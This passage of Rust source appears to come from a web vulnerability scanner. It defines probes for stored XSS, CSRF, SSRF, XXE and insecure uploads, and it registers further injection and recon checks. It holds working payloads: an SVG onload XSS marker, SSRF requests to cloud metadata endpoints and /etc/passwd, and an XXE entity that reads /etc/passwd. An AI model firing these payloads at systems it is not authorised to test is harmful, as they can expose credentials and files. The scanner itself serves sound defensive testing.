    Box::pin(async move {
        let pts = points2(&opts.endpoints);
        if pts.is_empty() {
            return vec![no_points(
                "stored-xss",
                "Stored cross-site scripting (XSS)",
                "is a saved value shown to others without escaping, so script runs for every visitor?",
                Impact::Write,
                &["CWE-79"],
            )];
        }
        let marker = format!("phxs{}", mark());
        let payload = format!("{marker}<svg/onload=1>");
        for (ep, name) in &pts {
            send.send(inject(ep, name, &payload, base)).await;
        }
        let mut paths: Vec<String> = vec!["/".into()];
        paths.extend(opts.endpoints.iter().map(|e| e.path.clone()));
        paths.dedup();
        let mut hit = None;
        for path in &paths {
            let ex = send.send(get(path.clone(), base)).await;
            if ex.res_body.contains(&payload) && looks_html(&ex) {
                hit = Some((path.clone(), ex));
                break;
            }
        }
        vec![AttackFinding {
            probe: "stored-xss".into(),
            title: hit.as_ref().map_or("No planted payload came back stored".into(), |(p, _)| format!("A stored value is shown unescaped and runs for every visitor ({p})")),
            severity: if hit.is_some() { Severity::Critical } else { Severity::Info },
            verdict: if hit.is_some() { Verdict::Vulnerable } else { Verdict::Blocked },
            impact: Impact::Write,
            cwe: cwes(&["CWE-79"]),
            what: "Stored XSS saves the attacker's script on the server; it then runs in the browser of everyone who views the page — no crafted link needed. It is the most damaging form of XSS.".into(),
            reading: hit.as_ref().map_or_else(
                || "The planted markers were not found reflected raw on any page re-read. Not a proof there is no stored XSS behind a step this crawler did not reach.".into(),
                |(p, _)| format!("A marker planted in a parameter came back raw inside the HTML at {p}. The value is stored and rendered unescaped. Confirm by loading that page and watching it execute."),
            ),
            proof: hit.map(|(_, e)| vec![clean(e)]).unwrap_or_default(),
            verified: None,
        }]
    })
}

fn csrf<'a>(send: &'a Sender, base: &'a str, opts: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        let forms: Vec<&Endpoint> = opts.endpoints.iter().filter(|e| e.method == Method::Post).collect();
        if forms.is_empty() {
            return vec![AttackFinding {
                probe: "csrf".into(),
                title: "No form to check for CSRF".into(),
                severity: Severity::Info,
                verdict: Verdict::Inconclusive,
                impact: Impact::Read,
                cwe: cwes(&["CWE-352"]),
                what: "does a state-changing form rely on the cookie alone, with no anti-CSRF token?".into(),
                reading: "The crawler found no POST form, so there was no state-changing form to check.".into(),
                proof: vec![],
                verified: None,
            }];
        }
        let home = send.send(get("/", base)).await;
        let set_cookie = home.res_headers.get("set-cookie").cloned().unwrap_or_default();
        let same_site = super::re_is_match(r"(?i)samesite=\s*(lax|strict)", &set_cookie);
        let open: Vec<&&Endpoint> = forms
            .iter()
            .filter(|f| {
                !f.body.as_ref().is_some_and(|b| {
                    b.keys().any(|n| super::re_is_match(r"(?i)csrf|token|authenticity|nonce|xsrf|verif", n))
                })
            })
            .collect();
        let hit = !open.is_empty() && !same_site;
        vec![AttackFinding {
            probe: "csrf".into(),
            title: if hit { format!("A form changes state with no CSRF token ({})", open.iter().map(|f| f.path.clone()).collect::<Vec<_>>().join(", ")) } else { "Forms carry a CSRF token or a SameSite cookie".into() },
            severity: if hit { Severity::Medium } else { Severity::Info },
            verdict: if hit { Verdict::Vulnerable } else { Verdict::Blocked },
            impact: Impact::Read,
            cwe: cwes(&["CWE-352"]),
            what: "Without an unpredictable token (or a SameSite cookie), a page an attacker controls can make the victim's browser submit a form to your site using their session — changing their data or settings.".into(),
            reading: if hit {
                format!("POST form(s) {} have no token field, and the session cookie is not SameSite. A cross-site page could submit them. Confirm by posting from another origin.", open.iter().map(|f| f.path.clone()).collect::<Vec<_>>().join(", "))
            } else {
                "The POST forms found carry a token field, or the cookie is SameSite — cross-site submission is blocked.".into()
            },
            proof: vec![clean(home)],
            verified: None,
        }]
    })
}

const URL_NAME: &str = r"(?i)url|uri|link|src|href|callback|webhook|dest|destination|target|feed|image|img|avatar|photo|load|fetch|proxy|site|domain|open|document|download|resource|endpoint|redirect|return|next";
const SSRF_PAYLOADS: [&str; 4] = [
    "http://169.254.169.254/latest/meta-data/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "file:///etc/passwd",
    "http://127.0.0.1/",
];
const SSRF_TELL: &str = r"(?i)root:[^:]*:0:0:|ami-id|instance-id|iam/security-credentials|computeMetadata|meta-data/";

fn is_urlish(name: &str, value: &str) -> bool {
    super::re_is_match(URL_NAME, name) || super::re_is_match(r"(?i)^https?://", value)
}

fn ssrf<'a>(send: &'a Sender, base: &'a str, opts: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        let pts: Vec<(Endpoint, String)> =
            points2(&opts.endpoints).into_iter().filter(|(ep, name)| is_urlish(name, &base_value(ep, name))).collect();
        if pts.is_empty() {
            return vec![no_points(
                "ssrf",
                "Server-side request forgery (SSRF)",
                "will a URL parameter make the server fetch an internal address, the metadata endpoint, or a file?",
                Impact::Read,
                &["CWE-918"],
            )];
        }
        let mut hit = None;
        for (ep, name) in &pts {
            let base_ex = send.send(inject(ep, name, &base_value(ep, name), base)).await;
            for payload in SSRF_PAYLOADS {
                let ex = send.send(inject(ep, name, payload, base)).await;
                if (200..300).contains(&ex.status)
                    && super::re_is_match(SSRF_TELL, &ex.res_body)
                    && !super::re_is_match(SSRF_TELL, &base_ex.res_body)
                {
                    hit = Some((at(ep, name), ex, payload));
                    break;
                }
            }
            if hit.is_some() {
                break;
            }
        }
        vec![AttackFinding {
            probe: "ssrf".into(),
            title: hit.as_ref().map_or("No URL parameter fetched an internal address".into(), |(w, ..)| format!("A URL parameter makes the server fetch an internal address ({w})")),
            severity: if hit.is_some() { Severity::High } else { Severity::Info },
            verdict: if hit.is_some() { Verdict::Vulnerable } else { Verdict::Blocked },
            impact: Impact::Read,
            cwe: cwes(&["CWE-918"]),
            what: "SSRF turns the server into the attacker's proxy: it can reach internal services behind the firewall, read the cloud metadata endpoint (often leaking credentials), or read local files.".into(),
            reading: hit.as_ref().map_or_else(
                || format!("No URL parameter returned internal/metadata/file content across the {} tested. Blind SSRF (no content returned) needs an out-of-band listener and is not covered here.", pts.len()),
                |(w, _, p)| format!("{w} fetched {p} and the response carried its content back. The server follows attacker-chosen URLs. Escalate to the metadata endpoint on a copy, carefully."),
            ),
            proof: hit.map(|(_, e, _)| vec![clean(e)]).unwrap_or_default(),
            verified: None,
        }]
    })
}

const XXE_MARK: &str = "PHXxxe42";

fn xxe<'a>(send: &'a Sender, base: &'a str, opts: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        let inband = format!("<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x \"{XXE_MARK}\">]><r>&x;</r>");
        let file = "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>";
        let mut paths: Vec<String> = vec!["/".into()];
        paths.extend(opts.endpoints.iter().filter(|e| e.method == Method::Post).map(|e| e.path.clone()));
        paths.dedup();
        let xmlh = |o: &str| {
            let mut h = same(o);
            h.insert("content-type".into(), "application/xml".into());
            h
        };
        let mut hit = None;
        for path in &paths {
            let m = send
                .send(Req {
                    method: "POST".into(),
                    path: path.clone(),
                    headers: xmlh(base),
                    body: Some(inband.clone()),
                })
                .await;
            if !m.res_body.contains(XXE_MARK) {
                continue;
            }
            let f = send
                .send(Req { method: "POST".into(), path: path.clone(), headers: xmlh(base), body: Some(file.into()) })
                .await;
            let read_file = super::re_is_match(r"root:[^:]*:0:0:", &f.res_body);
            hit = Some((path.clone(), if read_file { f } else { m }, read_file));
            break;
        }
        vec![AttackFinding {
            probe: "xxe".into(),
            title: hit.as_ref().map_or("No endpoint expanded an XML entity".into(), |(p, _, file)| format!("An endpoint expands XML entities{} ({p})", if *file { " and read a local file" } else { "" })),
            severity: match &hit {
                Some((_, _, true)) => Severity::Critical,
                Some(_) => Severity::High,
                None => Severity::Info,
            },
            verdict: if hit.is_some() { Verdict::Vulnerable } else { Verdict::Blocked },
            impact: Impact::Read,
            cwe: cwes(&["CWE-611"]),
            what: "An XML parser that resolves external entities lets an attacker read local files (passwords, keys) and make the server reach internal services — often a path to full compromise.".into(),
            reading: match &hit {
                Some((p, _, true)) => format!("{p} expanded an external entity and returned the contents of /etc/passwd. This is a confirmed file read via XXE. Escalate carefully on a copy."),
                Some((p, _, false)) => format!("{p} expanded our in-band entity (the marker came back), so the parser resolves entities. Try a SYSTEM file/URL entity to confirm impact on a copy."),
                None => format!("No endpoint expanded an XML entity across the {} path(s) tried. Endpoints that accept XML only behind a step the crawler missed are not covered.", paths.len()),
            },
            proof: hit.map(|(_, e, _)| vec![clean(e)]).unwrap_or_default(),
            verified: None,
        }]
    })
}

fn multipart(
    fields: &HashMap<String, String>,
    field: &str,
    filename: &str,
    file_type: &str,
    file_body: &str,
) -> (String, String) {
    let b = format!("----phx{}", mark());
    let mut body = String::new();
    for (k, v) in fields {
        body += &format!("--{b}\r\nContent-Disposition: form-data; name=\"{k}\"\r\n\r\n{v}\r\n");
    }
    body += &format!(
        "--{b}\r\nContent-Disposition: form-data; name=\"{field}\"; filename=\"{filename}\"\r\nContent-Type: {file_type}\r\n\r\n{file_body}\r\n--{b}--\r\n"
    );
    (body, format!("multipart/form-data; boundary={b}"))
}

fn uploaded_path(body: &str, marker: &str) -> Option<String> {
    if let Some(c) = super::re_cap(&format!(r"(/[A-Za-z0-9_./~-]*{marker}[A-Za-z0-9_./~-]*)"), body) {
        return Some(c);
    }
    let abs = super::re_cap(&format!(r#"https?://[^\s"'<>]*{marker}[^\s"'<>]*"#), body)?;
    Url::parse(&abs).ok().map(|u| format!("{}{}", u.path(), u.query().map(|q| format!("?{q}")).unwrap_or_default()))
}

fn upload<'a>(send: &'a Sender, base: &'a str, opts: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        let forms: Vec<&Endpoint> = opts.endpoints.iter().filter(|e| !e.files.is_empty()).collect();
        if forms.is_empty() {
            return vec![AttackFinding {
                probe: "file-upload".into(),
                title: "No file-upload form to test".into(),
                severity: Severity::Info,
                verdict: Verdict::Inconclusive,
                impact: Impact::Write,
                cwe: cwes(&["CWE-434"]),
                what: "does an upload accept a script/HTML file the server then stores or serves back?".into(),
                reading: "The crawler found no form with a file input, so there was no upload to test.".into(),
                proof: vec![],
                verified: None,
            }];
        }
        let marker = format!("phxup{}", &mark()[..6.min(mark().len())]);
        let filename = format!("{marker}.html");
        let payload = format!("<html><body><script>/*{marker}*/</script>{marker}</body></html>");
        let mut hit = None;
        let mut accepted: Option<(String, Exchange)> = None;
        'outer: for ep in &forms {
            for field in &ep.files {
                let (body, content_type) =
                    multipart(ep.body.as_ref().unwrap_or(&HashMap::new()), field, &filename, "text/html", &payload);
                let qs = query_string(&ep.query);
                let mut headers = same(base);
                headers.insert("content-type".into(), content_type);
                let path = format!("{}{}", ep.path, if qs.is_empty() { String::new() } else { format!("?{qs}") });
                let up = send.send(Req { method: "POST".into(), path, headers, body: Some(body) }).await;
                if up.status >= 400 || up.status == 0 {
                    continue;
                }
                accepted.get_or_insert((format!("{field} in POST {}", ep.path), up.clone()));
                let Some(path) = uploaded_path(&up.res_body, &marker) else { continue };
                let got = send.send(get(path.clone(), base)).await;
                if got.status == 200 && got.res_body.contains(&marker) {
                    let as_html =
                        got.res_headers.get("content-type").is_some_and(|c| c.to_lowercase().contains("text/html"));
                    hit = Some((format!("{field} in POST {}", ep.path), path, got, as_html));
                    break 'outer;
                }
            }
        }
        let bad = hit.as_ref().map(|(_, _, e, _)| e.clone()).or_else(|| accepted.as_ref().map(|(_, e)| e.clone()));
        vec![AttackFinding {
            probe: "file-upload".into(),
            title: match (&hit, &accepted) {
                (Some((w, _, _, html)), _) => format!("An uploaded HTML file is served back{} ({w})", if *html { " as HTML" } else { "" }),
                (None, Some((w, _))) => format!("An upload accepted an HTML file ({w})"),
                _ => "No upload accepted a dangerous file".into(),
            },
            severity: match (&hit, &accepted) {
                (Some((_, _, _, true)), _) => Severity::Critical,
                (Some(_), _) => Severity::High,
                (None, Some(_)) => Severity::Medium,
                _ => Severity::Info,
            },
            verdict: if bad.is_some() { Verdict::Vulnerable } else { Verdict::Blocked },
            impact: Impact::Write,
            cwe: cwes(&["CWE-434"]),
            what: "An upload that accepts executable or HTML content, and serves it back, lets an attacker store script that runs for other visitors — or, if the server executes it, run code outright.".into(),
            reading: match (&hit, &accepted) {
                (Some((_, path, _, true)), _) => format!("The uploaded file was served from {path} as text/html — script in it runs in a visitor's browser (stored XSS via upload). Confirm by opening {path}."),
                (Some((_, path, _, false)), _) => format!("The uploaded file was retrievable at {path}. Check whether a .html/.svg/.php is served or executed rather than downloaded."),
                (None, Some((w, _))) => format!("An HTML file was accepted by {w} (no rejection by type). Find where it is served to confirm it runs; restrict accepted types and serve uploads as attachments."),
                _ => "No file upload accepted an HTML file, or none was retrievable, across the form(s) found.".into(),
            },
            proof: bad.map(|e| vec![clean(e)]).unwrap_or_default(),
            verified: None,
        }]
    })
}

macro_rules! probe {
    ($id:expr, $label:expr, $impact:expr, $about:expr, $run:expr) => {
        Probe { id: $id, label: $label, impact: $impact, about: $about, run: $run }
    };
}

/// Site-wide probes: run once against the whole target, not per parameter.
pub static SITE_PROBES: [Probe; 3] = [
    probe!(
        "security-headers",
        "Response hardening (headers)",
        Impact::Read,
        "does the running server send the headers that keep the page safe in a browser?",
        headers
    ),
    probe!(
        "exposed-files",
        "Secret and internal files reachable over HTTP",
        Impact::Read,
        "is a .env, .git, backup, config or status page served to anyone who asks?",
        sensitive
    ),
    probe!(
        "open-ports",
        "Exposed ports and services (recon)",
        Impact::Read,
        "which TCP ports and services are open on the target host?",
        recon
    ),
];

/// phx-specific probes: the guard, folder confinement, and the known command points — only when it IS phx.
pub static PHX_PROBES: [Probe; 3] = [
    probe!(
        "guard-bypass",
        "Local-only guard (cross-site / DNS rebinding)",
        Impact::Read,
        "can a web page or a rebinding host reach the API that has no login?",
        guard
    ),
    probe!(
        "path-confinement",
        "Folder confinement (cwd outside the project)",
        Impact::Read,
        "does a cwd parameter let you point the server outside its project area?",
        confine
    ),
    probe!(
        "command-injection",
        "Command execution through a parameter (timing)",
        Impact::Rce,
        "does any free value (cwd, q, name) reach a shell, so a command runs on the target?",
        cmdi
    ),
];

/// Parameter probes: run against every endpoint the crawler found.
pub static POINT_PROBES: [Probe; 12] = [
    probe!(
        "reflected-xss",
        "Reflected cross-site scripting (XSS)",
        Impact::Read,
        "does a parameter come back unescaped inside the HTML, so a page can run attacker script?",
        xss
    ),
    probe!(
        "stored-xss",
        "Stored cross-site scripting (XSS)",
        Impact::Write,
        "is a saved value shown to others without escaping, so script runs for every visitor?",
        xss_stored
    ),
    probe!(
        "open-redirect",
        "Open redirect",
        Impact::Read,
        "will a parameter make the target redirect the browser to any outside URL?",
        redirect
    ),
    probe!(
        "sqli-error",
        "SQL injection (database error)",
        Impact::Read,
        "does a quote in a parameter make a database error surface in the response?",
        sqli
    ),
    probe!(
        "sqli-blind",
        "Blind SQL injection (time-based)",
        Impact::Read,
        "does a parameter delay the answer when asked to, proving a query runs even with no error shown?",
        sqli_blind
    ),
    probe!(
        "ssti",
        "Server-side template injection (SSTI)",
        Impact::Read,
        "does a parameter get evaluated by a template engine, so {{7*7}} comes back as 49?",
        ssti
    ),
    probe!(
        "ssrf",
        "Server-side request forgery (SSRF)",
        Impact::Read,
        "will a URL parameter make the server fetch an internal address, the metadata endpoint, or a file?",
        ssrf
    ),
    probe!(
        "xxe",
        "XML external entity (XXE)",
        Impact::Read,
        "does an endpoint parse XML and expand entities, so it can read files or reach internal URLs?",
        xxe
    ),
    probe!(
        "file-upload",
        "Insecure file upload",
        Impact::Write,
        "does an upload accept a script/HTML file the server then stores or serves back?",
        upload
    ),
    probe!(
        "command-injection",
        "Command execution through a parameter (timing)",
        Impact::Rce,
        "does any parameter reach a shell, so a command runs on the target?",
        cmdi_param
    ),
    probe!(
        "broken-access",
        "Broken access control (IDOR / BOLA)",
        Impact::Read,
        "can another account — or a signed-out visitor — read an object that is not theirs?",
        access
    ),
    probe!(
        "csrf",
        "Cross-site request forgery (CSRF)",
        Impact::Read,
        "does a state-changing form rely on the cookie alone, with no anti-CSRF token?",
        csrf
    ),
];

/// Everything, for callers (and tests) that just want the full list.
pub fn all_probes() -> Vec<&'static Probe> {
    SITE_PROBES.iter().chain(PHX_PROBES.iter()).chain(POINT_PROBES.iter()).collect()
}
